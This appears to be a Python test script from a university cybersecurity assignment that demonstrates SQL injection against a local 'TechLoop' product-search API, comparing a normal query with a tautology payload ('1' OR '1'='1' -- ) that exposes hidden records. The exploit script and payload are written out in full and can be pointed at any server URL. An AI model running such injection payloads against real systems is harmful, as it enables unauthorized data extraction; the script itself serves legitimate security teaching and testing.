#!/usr/bin/env python3
# ====================================================================
# Script de Prueba: PR-SQL-01 / Explotación de Validación Deficiente
# Materia: Ciberseguridad - Actividad 3 (TechLoop)
# ====================================================================

import argparse
import sys
import time

import requests

DEFAULT_PAYLOAD = "1' OR '1'='1' -- "


def encabezado(texto):
    print("\n" + "=" * 70)
    print(f" {texto}")
    print("=" * 70)


def consultar(sesion, url, termino):
    inicio = time.time()
    respuesta = sesion.get(url, params={"busqueda": termino}, timeout=10)
    latencia = round((time.time() - inicio) * 1000, 2)
    respuesta.raise_for_status()
    return respuesta.json(), latencia, respuesta.url


def prueba_busqueda_legitima(sesion, url):
    encabezado("1. PETICIÓN LEGÍTIMA: Búsqueda parcial de 'iPhone'")
    datos, latencia, url_final = consultar(sesion, url, "iPhone")
    productos = datos.get("productos", [])
    ocultos = [p for p in productos if p.get("oculto") == 1]

    print(f"URL consultada: {url_final}")
    print(f"Código HTTP recibido: 200")
    print(f"Tiempo de respuesta: {latencia} ms")
    print(f"Total de productos devueltos: {datos.get('total_resultados')}")
    for item in productos:
        print(f"  - [{item.get('id')}] {item.get('nombre')} | ${item.get('precio')}")

    correcto = len(productos) > 0 and not ocultos
    print(f"\nResultado: {'OK' if correcto else 'FALLO'} "
          f"(públicos={len(productos)}, ocultos={len(ocultos)})")
    return correcto


def prueba_inyeccion_sql(sesion, url, payload):
    encabezado("2. PETICIÓN MALICIOSA: Inyección SQL (Tautología)")
    datos, latencia, url_final = consultar(sesion, url, payload)
    productos = datos.get("productos", [])
    ocultos = [p for p in productos if p.get("oculto") == 1]

    print(f"URL consultada: {url_final}")
    print(f"Código HTTP recibido: 200")
    print(f"Tiempo de respuesta: {latencia} ms")
    print(f"Consulta ejecutada en servidor: {datos.get('consulta_ejecutada')}")
    print(f"\nTOTAL DE REGISTROS EXTRAÍDOS: {datos.get('total_resultados')}")

    for item in productos:
        marca = "OCULTO/FILTRADO" if item.get("oculto") == 1 else "PÚBLICO"
        print(f"  [{marca}] [{item.get('id')}] {item.get('nombre')} (${item.get('precio')})")

    correcto = len(ocultos) > 0
    print("-" * 70)
    if correcto:
        print("🚨 ¡VULNERABILIDAD DEMOSTRADA CON ÉXITO!")
        print(f"Se extrajeron {len(ocultos)} registros ocultos confidenciales.")
    else:
        print("⚠️ No se extrajeron registros ocultos. Revisa la carga útil o la BD.")
    return correcto


def main():
    parser = argparse.ArgumentParser(description="PR-SQL-01: inyección SQL en TechLoop")
    parser.add_argument("--url", default="http://localhost:3000", help="URL base del servidor")
    parser.add_argument("--payload", default=DEFAULT_PAYLOAD, help="Carga útil de tautología")
    argumentos = parser.parse_args()

    url = f"{argumentos.url.rstrip('/')}/api/productos/buscar"
    sesion = requests.Session()

    try:
        legitima = prueba_busqueda_legitima(sesion, url)
    except Exception as error:
        print(f"❌ Error en búsqueda legítima: {error}")
        return 1

    try:
        inyeccion = prueba_inyeccion_sql(sesion, url, argumentos.payload)
    except Exception as error:
        print(f"❌ Error en inyección SQL: {error}")
        return 1

    print("\n" + "=" * 70)
    print(f"RESUMEN PR-SQL-01: legítima={'PASS' if legitima else 'FAIL'} · "
          f"inyección={'PASS' if inyeccion else 'FAIL'}")
    print("=" * 70)
    return 0 if legitima and inyeccion else 1


if __name__ == "__main__":
    sys.exit(main())
